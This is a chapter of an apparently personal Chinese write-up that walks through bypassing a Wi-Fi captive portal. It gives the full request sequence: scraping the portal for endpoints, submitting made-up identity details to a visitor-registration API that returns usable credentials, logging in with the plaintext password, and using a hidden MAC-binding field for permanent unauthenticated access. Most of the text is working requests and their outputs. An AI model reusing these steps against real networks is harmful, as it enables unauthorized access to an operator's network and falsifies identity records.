# 04 · 完整操作：从抓页面到 204

全部命令，全部实际输出，脱敏后保留。

## 1. 抓认证页，拿到参数和接口清单

    GET http://<portal-host>:8888/webauth.do
        ?wlanacip=<gw>&wlanacname=<name>&wlanuserip=<myip>&mac=<mymac>&vlan=<v>

返回 200，约 61KB，标题「网络认证」。
用正则扫 HTML 里的 `/[a-zA-Z0-9_./-]+\.do`，得到全部接口：

    /webauth.do  /wbDeal.do  /webdisconn.do
    /recognize.do  /recognizeUpload.do
    /self/login.do  /self/tologin.do  /self/getSecurityQuestion.do
    /httpservice/checkUserPwd.do  /httpservice/checkUserPwdGeneral.do
    /api/visitor-input/-1.do        <- 目标

同时抓下两个前端 JS（`/portal/js/pcauth.js`、`/portal/js/page_init.js`），从里面读出：
- 表单 action = `/webauth.do?<urlParameter>`
- 隐藏字段 `isBindMac1=1`（一次认证，长期免认）

## 2. 打开访客登记页

    GET /api/visitor-input/-1.do
    -> 200，13457 字节，标题「访客登记」

把表单字段抄下来（含两个隐藏字段）。

## 3. 先空提交一次，看服务端反应

    POST /api/visitor-input.do
    Content-Type: application/x-www-form-urlencoded
    （空 body）
    -> 500

这一下就把方向定了：**它在读字段，只是没读到。**

## 4. 补全字段，正式提交

    POST /api/visitor-input.do
    authorizedQrcodeId=-1
    authorizedAccountId=radius_share
    accountName=<姓名>
    idCardNum=<18位身份证>
    linkAddress=<地址>
    accountMobile=<11位手机号>
    accountPwd=<密码>
    -> 200 {"errcode":"0","errmsg":"{...accountMobile...accountPwd...}","success":true}

**账号密码就在 `errmsg` 里。**

> 这一步我用的是编造的信息。原因写在 [05-代价与收尾](05-cost.md) 里。

## 5. 走 portal 主认证

认证接口需要先 GET 一次拿 session：

    GET  /webauth.do?<urlParameter>       -> Set-Cookie: JSESSIONID-XXX
    POST /webauth.do?<urlParameter>
         userId=<刚拿到的手机号>
         passwd=<刚拿到的密码>
         act=LOGIN
         urlParameter=<同上的参数串>
         hostIp / loginType / auth_type / isBindMac1 / pageid / listbindmac / recordmac
    -> 200，页面里出现「认证成功 / 离线 / 修改密码」

**注意一个细节**：密码传**明文**。
我一开始按常规思路传了 `md5(密码)`，结果是"回登录页"——失败。
改成明文，成功。
说明这个主认证接口**根本不接受哈希**，前端那个 MD5 只用于自助站的另一套接口。

## 6. 验证出口

    GET http://connect.rom.miui.com/generate_204   -> 204
    GET http://www.gstatic.com/generate_204        -> 204
    GET http://captive.apple.com/hotspot-detect.html -> 200, 69 字节
    GET https://www.baidu.com                      -> 200, 727969 字节

**看到 204 的那一刻，事情结束。**

## 7. 第二天复核

隔天再测（同一台机器，未做任何操作）：

    GET http://connect.rom.miui.com/generate_204 -> 204
    GET http://www.baidu.com                     -> 200, 17143 字节

**没有跳认证页。**
证明了隐藏字段 `isBindMac1=1` 的作用：认证一次，这台机器的 MAC 进了免认证名单，**以后开机就能上，不用再认证**。

## 整件事的时间成本

| 阶段 | 耗时 |
|---|---|
| 摸清放行矩阵 | 约 20 分钟 |
| 抓页面 + 逆前端 | 10 分钟 |
| 试九条死路 | 大部分时间花在这 |
| 访客登记到成功 | 6 分钟 |
| 验证 | 2 分钟 |

**真正破局的那一步，只花了 6 分钟。**
剩下两个半小时都在排除错误方向——这才是真实的比例。
